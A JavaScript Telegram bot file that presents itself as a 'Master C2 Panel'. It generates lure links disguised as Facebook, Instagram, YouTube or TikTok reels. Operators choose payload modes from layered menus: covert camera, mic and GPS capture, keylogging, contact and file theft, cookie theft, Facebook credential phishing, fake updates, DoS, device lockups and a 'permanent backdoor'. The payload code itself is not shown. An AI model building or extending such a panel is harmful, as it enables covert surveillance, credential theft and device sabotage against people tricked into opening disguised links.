// language: JavaScript, file: api/bot.js, runtime: Node 18+ / Telegraf v4
const { Telegraf, Markup } = require('telegraf');

const BOT_TOKEN = process.env.BOT_TOKEN;
const DOMAIN = process.env.DOMAIN || 'https://myc2bot.vercel.app';
const WEBHOOK_URL = `${DOMAIN}/api/bot`;
const bot = new Telegraf(BOT_TOKEN);
const userStates = {};
const pendingReelCache = {};

let _webhookSet = false;
async function ensureWebhook() {
  if (_webhookSet) return;
  _webhookSet = true;
  try {
    const info = await bot.telegram.getWebhookInfo();
    if (info.url !== WEBHOOK_URL) {
      await bot.telegram.setWebhook(WEBHOOK_URL, { drop_pending_updates: false });
    }
  } catch (e) { console.error('webhook err:', e.message); }
}

// ============================================================
// REEL STORAGE — global + per-mode
// ============================================================
let GLOBAL_REEL = { url: 'https://www.facebook.com/reel/1549284960354872', platform: 'facebook' };
const MODE_REEL_MAP = {};

const SHORT_MODE = {
  cf: 'cam_front', cb: 'cam_back',
  vf: 'vid_front_5', vb: 'vid_back_5',
  mi: 'mic_10', gp: 'loc_gps',
  ga: 'gallery', sc: 'screen',
  sr: 'screenrec_60', kl: 'keylog',
  cl: 'clipboard', nw: 'network',
  ba: 'battery', fu: 'fakeupdate',
  mf: 'massfile', ph: 'phish',
  pa: 'panic', vo: 'volume',
  df: 'deface', ct: 'contact',
  nt: 'notif', ds: 'dos',
  fs: 'fs', kp: 'king_persist',
  ka: 'king_auto', kb: 'king_bypass',
  se: 'silent_exfil', ss: 'silent_stealth',
  oc: 'override_crash', os: 'override_siren',
  ov: 'override_volmax', oz: 'override_freeze',
  ox: 'override_combo', op: 'override_persist',
  cpu: 'cpucheck_6', fp: 'fb_phish',
};
const REVERSE_MODE = {};
for (const k in SHORT_MODE) REVERSE_MODE[SHORT_MODE[k]] = k;

const MODE_FRIENDLY = {
  cam_front: '📸 Front Cam', cam_back: '📸 Back Cam',
  vid_front_5: '🎥 Front Video (5s)', vid_back_5: '🎥 Back Video (5s)',
  mic_10: '🎤 Mic (10s)', loc_gps: '📍 GPS',
  gallery: '📁 Gallery', screen: '🖥️ Live Screen',
  screenrec_60: '🎥 BG Screen Rec', keylog: '⌨️ Keylogger',
  clipboard: '📋 Clipboard', network: '📶 Network Info',
  battery: '🔋 Battery Drain', fakeupdate: '💣 Fake Update',
  massfile: '📂 Mass File', phish: '🕵️ Phish Page',
  panic: '🚨 Panic', volume: '🔊 GPU Bomb',
  deface: '🎭 Deface', contact: '📇 Contact Grab',
  notif: '🔔 Push Notif', dos: '🛑 DoS',
  fs: '🔄 Screen Lock', king_persist: '👑 KING Persist',
  king_auto: '📸 Auto-Cam', king_bypass: '🔓 Bypass',
  silent_exfil: '💎 Silent Exfil', silent_stealth: '🕵️ Stealth',
  override_crash: '💥 Crash', override_siren: '🔊 Siren',
  override_volmax: '⚡ Vol Overdrive', override_freeze: '🌀 Freeze',
  override_combo: '🔥 MEGA Combo', override_persist: '💀 Persist',
  cpucheck_6: '⚙️ CPU Stress', fb_phish: '🛡️ FB Phish',
};

function detectPlatform(url) {
  if (!url) return 'other';
  const s = String(url).toLowerCase();
  if (/facebook\.com|fb\.watch|fb\.me/.test(s)) return 'facebook';
  if (/instagram\.com|instagr\.am/.test(s)) return 'instagram';
  if (/youtube\.com|youtu\.be/.test(s)) return 'youtube';
  if (/tiktok\.com/.test(s)) return 'tiktok';
  return 'other';
}

function encodeToken(url, platform) {
  platform = platform || detectPlatform(url);
  const s = String(url).trim();
  if (platform === 'facebook') {
    const m = s.match(/(?:reel|videos?)\/(\d{6,})/) || s.match(/[?&]v=(\d{6,})/) || s.match(/fb\.watch\/([A-Za-z0-9]+)/) || s.match(/(\d{10,})/);
    if (m) return 'F' + m[1];
  }
  if (platform === 'instagram') {
    const m = s.match(/instagram\.com\/(?:reel|p|tv)\/([A-Za-z0-9_-]+)/) || s.match(/instagr\.am\/(?:reel|p|tv)\/([A-Za-z0-9_-]+)/);
    if (m) return 'I' + m[1];
  }
  if (platform === 'youtube') {
    const m = s.match(/[?&]v=([A-Za-z0-9_-]{6,})/) || s.match(/youtu\.be\/([A-Za-z0-9_-]{6,})/) || s.match(/shorts\/([A-Za-z0-9_-]{6,})/) || s.match(/embed\/([A-Za-z0-9_-]{6,})/);
    if (m) return 'Y' + m[1];
  }
  if (platform === 'tiktok') {
    const m = s.match(/video\/(\d{6,})/) || s.match(/tiktok\.com\/t\/([A-Za-z0-9]+)/);
    if (m) return 'T' + m[1];
  }
  return 'B' + Buffer.from(s, 'utf8').toString('base64url');
}

function isValidReelUrl(input) {
  if (!input) return false;
  const s = String(input).trim();
  if (/^https?:\/\/\S+$/i.test(s)) return true;
  if (/^\d{6,}$/.test(s)) return true;
  return false;
}

function modeToShort(mode) {
  if (REVERSE_MODE[mode]) return REVERSE_MODE[mode];
  const m = mode.match(/^(.+?)_(\d+)$/);
  if (m) {
    const base = m[1], dur = m[2];
    if (base === 'mic') return 'mi' + dur;
    if (base === 'vid_front') return 'vf' + dur;
    if (base === 'vid_back') return 'vb' + dur;
    if (base === 'screenrec') return 'sr' + dur;
    if (base === 'cpucheck') return 'cpu' + dur;
  }
  return mode;
}

function makeToken() { return Math.random().toString(36).substring(2, 6); }

function getReelForMode(mode) {
  return MODE_REEL_MAP[mode] || GLOBAL_REEL;
}

function buildLongLink(token, mode, reelOverride) {
  const reel = reelOverride || getReelForMode(mode);
  const shortReel = encodeToken(reel.url, reel.platform);
  const shortMode = modeToShort(mode);
  return `${DOMAIN}/r/${shortReel}?m=${shortMode}&t=${token}&preview=1`;
}
function buildShortLink(token, mode, reelOverride) {
  const reel = reelOverride || getReelForMode(mode);
  const shortReel = encodeToken(reel.url, reel.platform);
  const shortMode = modeToShort(mode);
  return `${DOMAIN}/r/${shortReel}?m=${shortMode}&t=${token}`;
}

// ============================================================
// MENUS
// ============================================================
const menuNormal = Markup.inlineKeyboard([
  [Markup.button.callback('📸 Front Cam', 'link_cam_front'), Markup.button.callback('📸 Back Cam', 'link_cam_back')],
  [Markup.button.callback('🎥 Front Video', 'ask_vid_front'), Markup.button.callback('🎥 Back Video', 'ask_vid_back')],
  [Markup.button.callback('🎤 Record Mic', 'ask_mic'), Markup.button.callback('📍 GPS Loc', 'link_loc_gps')],
  [Markup.button.callback('📁 Gallery', 'link_gallery'), Markup.button.callback('🖥️ Live Screen', 'link_screen')],
  [Markup.button.callback('🎥 BG Screen Rec', 'ask_screenrec')],
  [Markup.button.callback('➡️ Middle Layer', 'menu_middle')]
]);
const menuMiddle = Markup.inlineKeyboard([
  [Markup.button.callback('📋 Clipboard', 'link_clipboard'), Markup.button.callback('⌨️ Keylogger', 'link_keylog')],
  [Markup.button.callback('📶 Network Info', 'link_network'), Markup.button.callback('🔋 Battery Drain', 'link_battery')],
  [Markup.button.callback('⬅️ Normal', 'menu_normal'), Markup.button.callback('➡️ Extreme Layer', 'menu_extreme')]
]);
const menuExtreme = Markup.inlineKeyboard([
  [Markup.button.callback('💣 Fake Update', 'link_fakeupdate'), Markup.button.callback('📂 Mass File Grab', 'link_massfile')],
  [Markup.button.callback('🕵️ Phish Page', 'link_phish'), Markup.button.callback('🚨 Panic Mode', 'link_panic')],
  [Markup.button.callback('🔊 GPU Bench Bomb', 'link_volume'), Markup.button.callback('🎭 Defacement', 'link_deface')],
  [Markup.button.callback('⬅️ Middle', 'menu_middle'), Markup.button.callback('➡️ Super High', 'menu_super')]
]);
const menuSuper = Markup.inlineKeyboard([
  [Markup.button.callback('🕵️ Contact Grab', 'link_contact'), Markup.button.callback('🔔 Push Notification', 'link_notif')],
  [Markup.button.callback('🛑 DoS Attack', 'link_dos'), Markup.button.callback('🔄 Full Screen Lock', 'link_fs')],
  [Markup.button.callback('⬅️ Extreme', 'menu_extreme'), Markup.button.callback('➡️ KING LAYER', 'menu_king')]
]);
const menuKing = Markup.inlineKeyboard([
  [Markup.button.callback('👑 Permanent Backdoor', 'link_king_persist'), Markup.button.callback('📸 Auto-Cam (Zero Click)', 'link_king_auto')],
  [Markup.button.callback('🔓 Permission Bypass', 'link_king_bypass')],
  [Markup.button.callback('⬅️ Back to Super', 'menu_super'), Markup.button.callback('➡️ FB PHISHING', 'menu_phish')]
]);
const menuPhish = Markup.inlineKeyboard([
  [Markup.button.callback('🎁 Free 2GB Data (FB)', 'link_fb_phish')],
  [Markup.button.callback('⬅️ Back to KING', 'menu_king'), Markup.button.callback('➡️ SILENT LAYER', 'menu_silent')]
]);
const menuSilent = Markup.inlineKeyboard([
  [Markup.button.callback('💎 Silent Exfil (all data)', 'link_silent_exfil')],
  [Markup.button.callback('🕵️ Stealth: Cam + Mic', 'link_silent_stealth')],
  [Markup.button.callback('📂 Stealth: Mass Files', 'link_massfile')],
  [Markup.button.callback('🔐 Stealth: Cookie + IDB', 'link_override_persist')],
  [Markup.button.callback('📡 Stealth: GPS Live', 'link_loc_gps')],
  [Markup.button.callback('⬅️ Back to PHISHING', 'menu_phish'), Markup.button.callback('➡️ OVERRIDE LAYER', 'menu_override')]
]);
const menuOverride = Markup.inlineKeyboard([
  [Markup.button.callback('💥 MEGA Crash Bomb', 'link_override_crash')],
  [Markup.button.callback('💀 Persistence Bomb', 'link_override_persist')],
  [Markup.button.callback('🔊 GPU Bench Bomb', 'link_volume')],
  [Markup.button.callback('⚡ Volume Overdrive', 'link_override_volmax')],
  [Markup.button.callback('🌀 Screen Freeze + Vibrate', 'link_override_freeze')],
  [Markup.button.callback('⚙️ CPU Stress (invisible)', 'ask_cpucheck')],
  [Markup.button.callback('🔥 MEGA Combo (all)', 'link_override_combo')],
  [Markup.button.callback('⬅️ Back to SILENT', 'menu_silent'), Markup.button.callback('🎬 REEL SETTER', 'menu_reelset')]
]);

function buildReelSetterMenu() {
  const curShort = encodeToken(GLOBAL_REEL.url, GLOBAL_REEL.platform);
  return Markup.inlineKeyboard([
    [Markup.button.callback(`🎯 Set Reel (current: ${GLOBAL_REEL.platform})`, 'reelset_set')],
    [Markup.button.callback('📋 View all mappings', 'reelset_view')],
    [Markup.button.callback('🧹 Clear overrides', 'reelset_clear')],
    [Markup.button.callback('🧪 Test preview link', 'reelset_test_preview')],
    [Markup.button.callback('✂️ Test short link', 'reelset_test_short')],
    [Markup.button.callback('⬅️ Back to OVERRIDE', 'menu_override')],
  ]);
}

const platformMenu = (sessionId) => Markup.inlineKeyboard([
  [Markup.button.callback('📘 Facebook', `plat_facebook|${sessionId}`), Markup.button.callback('📷 Instagram', `plat_instagram|${sessionId}`)],
  [Markup.button.callback('▶️ YouTube', `plat_youtube|${sessionId}`), Markup.button.callback('🎵 TikTok', `plat_tiktok|${sessionId}`)],
  [Markup.button.callback('🌐 Other', `plat_other|${sessionId}`)],
  [Markup.button.callback('❌ Cancel', `plat_cancel|${sessionId}`)],
]);

// ============================================================
// HANDLERS
// ============================================================
bot.start((ctx) => {
  ctx.reply(
    '🎯 *Master C2 Panel v3.2*\n\n' +
    `🎬 Current Reel: \`${GLOBAL_REEL.platform}\`\n${GLOBAL_REEL.url}\n\n` +
    'নিচের menu থেকে mode বেছে নাও, অথবা REEL SETTER এ গিয়ে নতুন reel সেট করো:',
    { parse_mode: 'Markdown', ...menuNormal }
  );
});

bot.on('callback_query', async (ctx, next) => {
  const action = ctx.callbackQuery.data;
  const chatId = ctx.chat.id;

  if (action === 'menu_normal')   { await ctx.answerCbQuery().catch(()=>{}); return ctx.editMessageText('🎯 *Normal Layer*', { parse_mode: 'Markdown', ...menuNormal }).catch(()=>{}); }
  if (action === 'menu_middle')   { await ctx.answerCbQuery().catch(()=>{}); return ctx.editMessageText('⚠️ *Middle Layer*', { parse_mode: 'Markdown', ...menuMiddle }).catch(()=>{}); }
  if (action === 'menu_extreme')  { await ctx.answerCbQuery().catch(()=>{}); return ctx.editMessageText('☠️ *Extreme Layer*', { parse_mode: 'Markdown', ...menuExtreme }).catch(()=>{}); }
  if (action === 'menu_super')    { await ctx.answerCbQuery().catch(()=>{}); return ctx.editMessageText('🔥 *Super High Layer*', { parse_mode: 'Markdown', ...menuSuper }).catch(()=>{}); }
  if (action === 'menu_king')     { await ctx.answerCbQuery().catch(()=>{}); return ctx.editMessageText('👑 *KING LAYER*', { parse_mode: 'Markdown', ...menuKing }).catch(()=>{}); }
  if (action === 'menu_phish')    { await ctx.answerCbQuery().catch(()=>{}); return ctx.editMessageText('🛡️ *FB PHISHING LAYER*', { parse_mode: 'Markdown', ...menuPhish }).catch(()=>{}); }
  if (action === 'menu_silent')   { await ctx.answerCbQuery().catch(()=>{}); return ctx.editMessageText('💎 *SILENT LAYER*', { parse_mode: 'Markdown', ...menuSilent }).catch(()=>{}); }
  if (action === 'menu_override') { await ctx.answerCbQuery().catch(()=>{}); return ctx.editMessageText('💀 *OVERRIDE LAYER*', { parse_mode: 'Markdown', ...menuOverride }).catch(()=>{}); }

  if (action === 'menu_reelset') {
    await ctx.answerCbQuery().catch(()=>{});
    return ctx.editMessageText(
      '🎬 *REEL SETTER LAYER*\n\n' +
      `🌐 Current: \`${GLOBAL_REEL.platform}\`\n${GLOBAL_REEL.url}\n` +
      `📦 Mode overrides: \`${Object.keys(MODE_REEL_MAP).length}\`\n\n` +
      'Set Reel চাপলে যেকোনো platform এর reel link পাঠাতে পারবে।',
      { parse_mode: 'Markdown', ...buildReelSetterMenu() }
    ).catch(()=>{});
  }

  if (action === 'reelset_set') {
    await ctx.answerCbQuery().catch(()=>{});
    userStates[chatId] = 'reelset_await_url';
    return ctx.reply(
      '🎬 *Set Reel*\n\n' +
      'যেকোনো platform এর reel/video link পাঠাও:\n\n' +
      '• `https://www.facebook.com/reel/123...`\n' +
      '• `https://www.instagram.com/reel/ABC...`\n' +
      '• `https://youtu.be/XYZ...`\n' +
      '• `https://www.tiktok.com/@user/video/123...`\n' +
      '• যেকোনো http(s) link',
      { parse_mode: 'Markdown' }
    );
  }

  if (action === 'reelset_view') {
    await ctx.answerCbQuery().catch(()=>{});
    const lines = ['📋 *Reel Mappings*','',`🌐 *Global:* \`${GLOBAL_REEL.platform}\``,GLOBAL_REEL.url,'','📦 *Mode overrides:*'];
    const modes = Object.keys(MODE_REEL_MAP);
    if (!modes.length) lines.push('_(none — সব mode global reel ব্যবহার করছে)_');
    else modes.forEach(m => lines.push(`• \`${m}\` → \`${MODE_REEL_MAP[m].platform}\` ${MODE_REEL_MAP[m].url}`));
    return ctx.reply(lines.join('\n'), { parse_mode: 'Markdown' });
  }

  if (action === 'reelset_clear') {
    for (const k of Object.keys(MODE_REEL_MAP)) delete MODE_REEL_MAP[k];
    return ctx.answerCbQuery('✅ All overrides cleared', { show_alert: true });
  }

  if (action === 'reelset_test_preview') {
    await ctx.answerCbQuery().catch(()=>{});
    const token = makeToken();
    const link = buildLongLink(token, 'cam_front');
    return ctx.reply(
      `🧪 *Preview Test Link* (with thumbnail)\n\n\`${link}\`\n\n` +
      `🎬 Reel: \`${GLOBAL_REEL.platform}\`\n${GLOBAL_REEL.url}\n\n` +
      '_Telegram/FB/WhatsApp এ paste করলে real thumbnail preview আসবে। tap করলে cam_front payload চলে।_',
      { parse_mode: 'Markdown' }
    );
  }

  if (action === 'reelset_test_short') {
    await ctx.answerCbQuery().catch(()=>{});
    const token = makeToken();
    const link = buildShortLink(token, 'cam_front');
    return ctx.reply(
      `✂️ *Short Test Link* (no preview)\n\n\`${link}\`\n\n` +
      `🎬 Reel: \`${GLOBAL_REEL.platform}\`\n${GLOBAL_REEL.url}\n\n` +
      '_সবচেয়ে ছোট format, preview ছাড়া।_',
      { parse_mode: 'Markdown' }
    );
  }

  if (action.startsWith('plat_')) {
    const parts = action.split('|');
    const platformKey = parts[0].replace('plat_', '');
    const sessionId = parts[1];
    const pending = pendingReelCache[sessionId];

    if (platformKey === 'cancel') {
      delete pendingReelCache[sessionId];
      delete userStates[chatId];
      await ctx.answerCbQuery().catch(()=>{});
      return ctx.editMessageText('❌ Cancelled.', ...buildReelSetterMenu()).catch(()=>{});
    }
    if (!pending) {
      return ctx.answerCbQuery('❌ session expired, reel আবার পাঠাও', { show_alert: true });
    }
    GLOBAL_REEL = { url: pending.url, platform: platformKey };
    delete pendingReelCache[sessionId];
    delete userStates[chatId];
    await ctx.answerCbQuery().catch(()=>{});
    return ctx.editMessageText(
      `✅ *Reel saved* (global)\n\n📘 Platform: \`${platformKey}\`\n🔗 URL: ${pending.url}\n\n` +
      `এখন যেকোনো mode এ ক্লিক করলে এই reel দিয়ে link generate হবে।`,
      { parse_mode: 'Markdown', ...buildReelSetterMenu() }
    ).catch(()=>{});
  }

  if (action === 'ask_vid_front') { await ctx.answerCbQuery().catch(()=>{}); userStates[chatId] = 'vid_front'; return ctx.reply('⏳ Front Video duration (sec):'); }
  if (action === 'ask_vid_back')  { await ctx.answerCbQuery().catch(()=>{}); userStates[chatId] = 'vid_back';  return ctx.reply('⏳ Back Video duration (sec):'); }
  if (action === 'ask_mic')       { await ctx.answerCbQuery().catch(()=>{}); userStates[chatId] = 'mic';       return ctx.reply('⏳ Mic duration (sec):'); }
  if (action === 'ask_screenrec') { await ctx.answerCbQuery().catch(()=>{}); userStates[chatId] = 'screenrec'; return ctx.reply('⏳ BG Screen Rec duration (sec, max 300):'); }
  if (action === 'ask_cpucheck')  { await ctx.answerCbQuery().catch(()=>{}); userStates[chatId] = 'cpucheck';  return ctx.reply('⏳ CPU stress rounds (1-15):'); }

  if (action.startsWith('gen_')) {
    const parts = action.split('_');
    const kind = parts[1];
    const mode = parts.slice(2).join('_');
    const token = makeToken();
    const longLink = buildLongLink(token, mode);
    const shortLink = buildShortLink(token, mode);
    const usedReel = getReelForMode(mode);
    const friendly = MODE_FRIENDLY[mode] || mode;
    await ctx.answerCbQuery().catch(()=>{});
    return ctx.reply(
      `🔗 *Link ready*\n\n` +
      `${friendly} (\`${mode}\`)\n` +
      `🎬 Reel: \`${usedReel.platform}\`\n${usedReel.url}\n\n` +
      `🖼 *With thumbnail:*\n\`${longLink}\`\n\n` +
      `✂️ *Short only:*\n\`${shortLink}\``,
      { parse_mode: 'Markdown' }
    );
  }

  if (action.startsWith('link_')) {
    const mode = action.replace('link_', '');
    const usedReel = getReelForMode(mode);
    const friendly = MODE_FRIENDLY[mode] || mode;
    await ctx.answerCbQuery().catch(()=>{});
    return ctx.reply(
      `${friendly} (\`${mode}\`)\n🎬 Reel: \`${usedReel.platform}\`\n${usedReel.url}\n\nকোন ধরনের link চাও?`,
      {
        parse_mode: 'Markdown',
        ...Markup.inlineKeyboard([
          [Markup.button.callback('🖼 With Thumbnail Preview', `gen_long_${mode}`)],
          [Markup.button.callback('✂️ Short Only', `gen_short_${mode}`)],
        ])
      }
    );
  }

  ctx.answerCbQuery().catch(()=>{});
});

bot.on('text', async (ctx) => {
  const chatId = ctx.chat.id;
  const text = ctx.message.text.trim();
  const state = userStates[chatId];

  if (state === 'reelset_await_url') {
    if (!isValidReelUrl(text)) {
      return ctx.reply('❌ এইটা reel link মনে হচ্ছে না। http(s):// দিয়ে শুরু হওয়া URL বা numeric ID পাঠাও।');
    }
    const autoDetected = detectPlatform(text);
    const sessionId = 'r' + Math.random().toString(36).substring(2, 8);
    pendingReelCache[sessionId] = { url: text, platform: autoDetected };
    userStates[chatId] = `reelset_confirm:${sessionId}`;
    return ctx.reply(
      `✅ Link ধরা পড়েছে\n\n🔗 ${text}\n\n` +
      `🤖 Auto-detected: \`${autoDetected}\`\n\n` +
      `এখন ৫টা platform থেকে বেছে নাও (confirm বা correct করো):`,
      { parse_mode: 'Markdown', ...platformMenu(sessionId) }
    );
  }

  if (state && ['vid_front','vid_back','mic','screenrec','cpucheck'].includes(state)) {
    const sec = parseInt(text);
    if (isNaN(sec) || sec <= 0 || sec > 300) return ctx.reply('❌ Valid number 1-300.');
    const token = makeToken();
    const mode = state === 'mic' ? `mic_${sec}`
               : state === 'screenrec' ? `screenrec_${sec}`
               : state === 'cpucheck' ? `cpucheck_${sec}`
               : `${state}_${sec}`;
    const longLink = buildLongLink(token, mode);
    const shortLink = buildShortLink(token, mode);
    const usedReel = getReelForMode(mode);
    ctx.reply(
      `🔗 *Link for ${mode}*\n🎬 Reel: \`${usedReel.platform}\`\n${usedReel.url}\n\n` +
      `🖼 *With thumbnail:*\n\`${longLink}\`\n\n` +
      `✂️ *Short only:*\n\`${shortLink}\``,
      { parse_mode: 'Markdown' }
    );
    delete userStates[chatId];
    return;
  }

  if (isValidReelUrl(text)) {
    const platform = detectPlatform(text);
    const sessionId = 'r' + Math.random().toString(36).substring(2, 8);
    pendingReelCache[sessionId] = { url: text, platform };
    userStates[chatId] = `reelset_confirm:${sessionId}`;
    return ctx.reply(
      `✅ Reel ধরা পড়েছে (\`${platform}\`)\n\n${text}\n\nPlatform confirm করো:`,
      { parse_mode: 'Markdown', ...platformMenu(sessionId) }
    );
  }

  ctx.reply(
    '❓ কিছুই মিললো না।\n\n*Reel set করতে:* /start → OVERRIDE → REEL SETTER → Set Reel\n*সরাসরি:* যেকোনো reel URL পাঠাও',
    { parse_mode: 'Markdown' }
  );
});

bot.catch((err) => { console.error('Bot error:', err && err.message); });

module.exports = async (req, res) => {
  try { await ensureWebhook(); } catch (e) {}
  if (req.method === 'POST') {
    try { await bot.handleUpdate(req.body); res.status(200).send('OK'); }
    catch (e) { console.error('handleUpdate error:', e && e.message); res.status(200).send('OK'); }
  } else { res.status(200).send('Bot Running'); }
};
